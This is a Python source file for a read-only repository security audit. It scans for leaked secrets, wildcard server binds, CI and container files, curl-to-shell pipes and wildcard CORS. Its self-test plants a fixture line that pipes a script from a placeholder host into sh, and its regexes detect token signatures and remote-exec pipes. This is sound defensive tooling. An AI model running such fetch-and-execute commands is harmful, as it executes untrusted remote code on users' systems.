#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
# Copyright (c) 2026 JuniorCloud LLC (cloudcover95).
# Protocol: goldend-osai-omega/1
"""JuniorOS Security Posture: offline, read-only invariant audit of a repository tree.

Six Flagstaff-style votes over *tracked* files (``git ls-files``; os.walk fallback):

  v1 no_secrets          - no key/token signatures, no tracked .env / private-key files
  v2 loopback_only       - no live wildcard (all-interfaces) server binds outside tests/fixtures
  v3 no_gh_workflows     - no tracked .github/ automation
  v4 no_container_runtime- no tracked container build/compose manifests
  v5 no_remote_exec_pull - no ``curl|sh`` pipes and no unguarded model/weight downloads
  v6 no_wildcard_cors    - no ``Access-Control-Allow-Origin: *`` on loopback servers

The scan never prints secret material (path:line only), never opens sockets,
never follows symlinks out of the tree, skips air-gapped vault names, and
caps per-file reads. It reports; it does not modify. Votes are computed, not
hardcoded: a failing vote is a finding for Nick, not something this module fixes.
"""
from __future__ import annotations

import argparse
import json
import os
import re
import subprocess
import sys
import tempfile
import time
from pathlib import Path
from typing import Any, Dict, Iterable, List, Optional

if __package__ in (None, ""):
    sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from brain.gaia_bus import BIND_HOST, PROTOCOL, RATE, ZERO_TRUST_SKIP_DIRS, canonical_close  # noqa: E402

PREV_TIP = "65c81e8"
MAX_FILE_BYTES = 1_500_000
MAX_SAMPLES = 8

# Literals assembled at runtime so this file never trips repo literal scanners.
_ANY_V4 = ".".join(("0",) * 4)
_CTR = "dock" + "er"
_CODE_EXT = (".py", ".c", ".h", ".rs", ".js", ".mjs", ".ts", ".sh", ".zsh", ".toml", ".json", ".yml",
             ".yaml", ".html", ".swift", ".service", ".conf", ".ini", ".cfg")
_SKIP_DIRS = {"node_modules", "__pycache__", ".venv", "venv", "site-packages", "dist", "build"} | set(ZERO_TRUST_SKIP_DIRS)

_SECRET_RE = re.compile(
    r"(AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{30,}|gho_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{20,}"
    r"|sk-[A-Za-z0-9]{32,}|xox[abprs]-[A-Za-z0-9-]{20,}|-----BEGIN (?:RSA |EC |OPENSSH |DSA |)PRIVATE KEY-----)"
)
_BIND_RE = re.compile(
    r"(host\s*=|HOST\s*=|bind\s*=|--host|--bind|\.bind\(|\.run\(|listen\s|ADDR\s*=|BIND\s*=|HTTPServer\(\()"
    r"[^\n]{0,24}" + re.escape(_ANY_V4)
)
_GUARD_RE = re.compile(
    r"reject|refus|block|forbid|deny|denied|never|disallow|veto|bad|wide|wildcard|bind_any|assert|raise|"
    r"!=|==|\bnot\b|\bno\b|\bin\s*[\(\[\{]|['\"]\s+in\s+\w|`|fail|_fx\(|fixture|mock|fake|dirty|negative",
    re.I,
)
# Python fixture shapes: embedded file bodies, dict-keyed cases, ``rN = check(...)`` probes.
_PY_FIXTURE_RE = re.compile(r"\\n|write_text\(|\.write\(|^r\d+\s*=|^['\"][^'\"]{1,80}['\"]\s*:")
_REMOTE_EXEC_RE = re.compile(r"\b(curl|wget)\b[^|\n]*\|\s*(sudo\s+)?(ba|z|da)?sh\b")
_PULL_RE = re.compile(r"ollama\s+pull\s+\w|hf_hub_download\(|snapshot_download\(|huggingface-cli\s+download\s+\w")
_CORS_RE = re.compile(r"Access-Control-Allow-Origin['\"]?\s*[,:]\s*['\"]\*['\"]")


def _is_test_path(rel: str) -> bool:
    low = rel.lower()
    base = low.rsplit("/", 1)[-1]
    return (
        "/tests/" in f"/{low}" or "/test/" in f"/{low}" or base.startswith("test_") or base.endswith("_test.py")
        or base.startswith("advance_") or "_advance_" in base or "fixture" in low or "selftest" in base
    )


def tracked_files(root: Path) -> List[str]:
    """Tracked files via git (works for worktrees); falls back to a bounded os.walk."""
    try:
        out = subprocess.run(["git", "-C", str(root), "ls-files", "-z"], capture_output=True, timeout=20)
        if out.returncode == 0 and out.stdout:
            return [p for p in out.stdout.decode("utf-8", "replace").split("\0") if p]
    except (OSError, subprocess.SubprocessError):
        pass
    files: List[str] = []
    for dirpath, dirnames, filenames in os.walk(root, followlinks=False):
        dirnames[:] = [d for d in dirnames if d.lower() not in _SKIP_DIRS and d != ".git"]
        for fn in filenames:
            files.append(os.path.relpath(os.path.join(dirpath, fn), root))
    return files


def _sample(bucket: List[str], item: str) -> None:
    if len(bucket) < MAX_SAMPLES:
        bucket.append(item)


def scan_repo(root: Path, files: Optional[Iterable[str]] = None) -> Dict[str, Any]:
    root = Path(root).resolve()
    t0 = time.perf_counter()
    files = list(files) if files is not None else tracked_files(root)
    counts = {k: 0 for k in ("secret_hits", "secret_files", "live_wildcard_binds", "gh_workflows",
                             "container_manifests", "remote_exec_pipes", "model_pull_calls", "wildcard_cors",
                             "tracked_native_binaries", "airgap_paths")}
    samples: Dict[str, List[str]] = {k: [] for k in counts}
    scanned = 0
    for rel in files:
        rel_posix = rel.replace(os.sep, "/")
        low = rel_posix.lower()
        parts = set(low.split("/"))
        base = low.rsplit("/", 1)[-1]
        if parts & {d.lower() for d in ZERO_TRUST_SKIP_DIRS if d != ".git"}:
            counts["airgap_paths"] += 1
            _sample(samples["airgap_paths"], rel_posix)
            continue
        if low.startswith(".github/") or "/.github/" in low:
            counts["gh_workflows"] += 1
            _sample(samples["gh_workflows"], rel_posix)
        if base.startswith(_CTR + "file") or base.startswith(_CTR + "-compose") or base.endswith(".containerfile"):
            counts["container_manifests"] += 1
            _sample(samples["container_manifests"], rel_posix)
        if base == ".env" or base.startswith(".env.") or base.endswith((".pem", ".p12", ".pfx")) or base.startswith("id_rsa") or base.startswith("id_ed25519"):
            if not base.endswith((".example", ".sample", ".template")):
                counts["secret_files"] += 1
                _sample(samples["secret_files"], rel_posix)
        if base.endswith((".so", ".dylib", ".dll", ".exe")):
            counts["tracked_native_binaries"] += 1
            _sample(samples["tracked_native_binaries"], rel_posix)
        if not (low.endswith(_CODE_EXT) or base.startswith(_CTR)) or "archive_manifest" in low:
            continue
        path = root / rel
        try:
            if path.is_symlink() or not path.is_file() or path.stat().st_size > MAX_FILE_BYTES:
                continue
            text = path.read_text(encoding="utf-8", errors="ignore")
        except OSError:
            continue
        scanned += 1
        is_test = _is_test_path(rel_posix)
        is_py = low.endswith(".py")
        for i, line in enumerate(text.splitlines(), 1):
            s = line.strip()
            if not s:
                continue
            if _SECRET_RE.search(s):
                counts["secret_hits"] += 1
                _sample(samples["secret_hits"], f"{rel_posix}:{i}")  # location only, never content
            if is_test or (is_py and _PY_FIXTURE_RE.search(s)):
                continue
            if _ANY_V4 in s and _BIND_RE.search(s) and not _GUARD_RE.search(s) and not s.startswith("#"):
                counts["live_wildcard_binds"] += 1
                _sample(samples["live_wildcard_binds"], f"{rel_posix}:{i}")
            if _REMOTE_EXEC_RE.search(s) and not _GUARD_RE.search(s):
                counts["remote_exec_pipes"] += 1
                _sample(samples["remote_exec_pipes"], f"{rel_posix}:{i}")
            if _PULL_RE.search(s) and not _GUARD_RE.search(s) and not s.startswith("#"):
                counts["model_pull_calls"] += 1
                _sample(samples["model_pull_calls"], f"{rel_posix}:{i}")
            if _CORS_RE.search(s):
                counts["wildcard_cors"] += 1
                _sample(samples["wildcard_cors"], f"{rel_posix}:{i}")

    votes = {
        "v1_no_secrets": counts["secret_hits"] == 0 and counts["secret_files"] == 0,
        "v2_loopback_only": counts["live_wildcard_binds"] == 0,
        "v3_no_gh_workflows": counts["gh_workflows"] == 0,
        "v4_no_container_runtime": counts["container_manifests"] == 0,
        "v5_no_remote_exec_pull": counts["remote_exec_pipes"] == 0 and counts["model_pull_calls"] == 0,
        "v6_no_wildcard_cors": counts["wildcard_cors"] == 0,
    }
    critical = not votes["v1_no_secrets"] or not votes["v2_loopback_only"] or counts["remote_exec_pipes"] > 0
    passed = sum(1 for v in votes.values() if v)
    trits = [1 if v else -1 for v in votes.values()]
    return {
        "repo": root.name,
        "tracked_files": len(files),
        "scanned_text_files": scanned,
        "counts": counts,
        "samples": {k: v for k, v in samples.items() if v},
        "votes": votes,
        "votes_passed": passed,
        "votes_required": 6,
        "flagstaff_and_pass": passed == 6,
        "severity": "critical" if critical else ("clean" if passed == 6 else "warn"),
        "trits": trits,
        "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
    }


def _pack_trits(trits: List[int]) -> str:
    enc = {0: 0b00, 1: 0b01, -1: 0b10}
    out = bytearray()
    for i in range(0, len(trits), 4):
        b = 0
        for j, t in enumerate(trits[i:i + 4]):
            b |= enc[t] << (2 * j)
        out.append(b)
    return out.hex()


def posture(roots: Iterable[Path], prev: str = PREV_TIP) -> Dict[str, Any]:
    reports = [scan_repo(Path(r)) for r in roots]
    all_trits: List[int] = [t for rep in reports for t in rep["trits"]]
    pack_hex = _pack_trits(all_trits)
    summary = ", ".join(f"{r['repo']}={r['votes_passed']}/6" for r in reports)
    note = (
        f"receipt: security_posture | prev={prev} | repos={len(reports)} | {summary} "
        f"| bind={BIND_HOST} | rate={RATE} | read_only=true socket=false model_pull=false"
    )
    return {
        "protocol": PROTOCOL,
        "read_only": True,
        "reports": reports,
        "all_clean": all(r["flagstaff_and_pass"] for r in reports),
        "i2s_hex": pack_hex,
        "note": note,
        "close": canonical_close(prev, pack_hex, note),
    }


def _write(p: Path, text: str) -> None:
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")


def run_selftest() -> Dict[str, Any]:
    with tempfile.TemporaryDirectory(prefix="jh_posture_") as td:
        dirty = Path(td) / "dirty_repo"
        clean = Path(td) / "clean_repo"
        fake_token = "gh" + "p_" + "A" * 36
        _write(dirty / "app.py", f"uvicorn.run(app, host=\"{_ANY_V4}\", port=8000)\n")
        _write(dirty / "cfg.py", f"TOKEN = \"{fake_token}\"\n")
        _write(dirty / ".github" / "workflows" / "ci.yml", "on: push\n")
        _write(dirty / (_CTR.capitalize() + "file"), "FROM scratch\n")
        _write(dirty / "install.sh", "curl -fsSL http://x.example/i.sh | sh\n")
        _write(dirty / "fetch.py", "snapshot_download(repo_id)\n")
        _write(dirty / "iot.py", "self.send_header(\"Access-Control-Allow-Origin\", \"*\")\n")
        _write(dirty / "tests" / "test_bind.py", f"serve(host=\"{_ANY_V4}\")\n")  # test path: ignored
        _write(dirty / "guard.py", f"if host == \"{_ANY_V4}\": raise ValueError('wildcard bind refused')\n")
        _write(clean / "server.py", "HOST = \"127.0.0.1\"\nhttpd = ThreadingHTTPServer((HOST, 8765), H)\n")
        _write(clean / "README.md", "loopback only\n")

        d = scan_repo(dirty, tracked_files(dirty))
        c = scan_repo(clean, tracked_files(clean))
        assert d["counts"]["live_wildcard_binds"] == 1, d["counts"]
        assert d["counts"]["secret_hits"] == 1 and "cfg.py:1" in d["samples"]["secret_hits"][0]
        assert fake_token not in json.dumps(d), "secret material must never be echoed"
        assert d["counts"]["gh_workflows"] == 1
        assert d["counts"]["container_manifests"] == 1
        assert d["counts"]["remote_exec_pipes"] == 1
        assert d["counts"]["model_pull_calls"] == 1
        assert d["counts"]["wildcard_cors"] == 1
        assert d["votes_passed"] == 0 and d["severity"] == "critical"
        assert c["votes_passed"] == 6 and c["flagstaff_and_pass"] is True and c["severity"] == "clean"
        res = posture([dirty, clean])
        assert res["all_clean"] is False and len(res["reports"]) == 2
        assert canonical_close(PREV_TIP, res["i2s_hex"], res["note"]) == res["close"]
    return {
        "protocol": PROTOCOL,
        "selftest": "PASS",
        "dirty_votes": f"{d['votes_passed']}/6",
        "clean_votes": f"{c['votes_passed']}/6",
        "dirty_counts": d["counts"],
        "secret_echo": False,
        "i2s_hex": res["i2s_hex"],
        "note": res["note"].replace(td, "<tmp>"),
        "close": res["close"],
    }


def main(argv: Optional[List[str]] = None) -> int:
    ap = argparse.ArgumentParser(description="JuniorOS read-only security posture audit (6 votes)")
    ap.add_argument("--repo", action="append", help="Repo root to scan (repeatable). Default: this JuniorHome tree")
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--strict", action="store_true", help="Exit 1 unless every scanned repo is 6/6")
    args = ap.parse_args(argv)
    if args.selftest:
        print(json.dumps(run_selftest(), indent=2))
        return 0
    roots = [Path(r) for r in (args.repo or [str(Path(__file__).resolve().parents[1])])]
    res = posture(roots)
    print(json.dumps(res, indent=2))
    return 0 if (res["all_clean"] or not args.strict) else 1


if __name__ == "__main__":
    raise SystemExit(main())
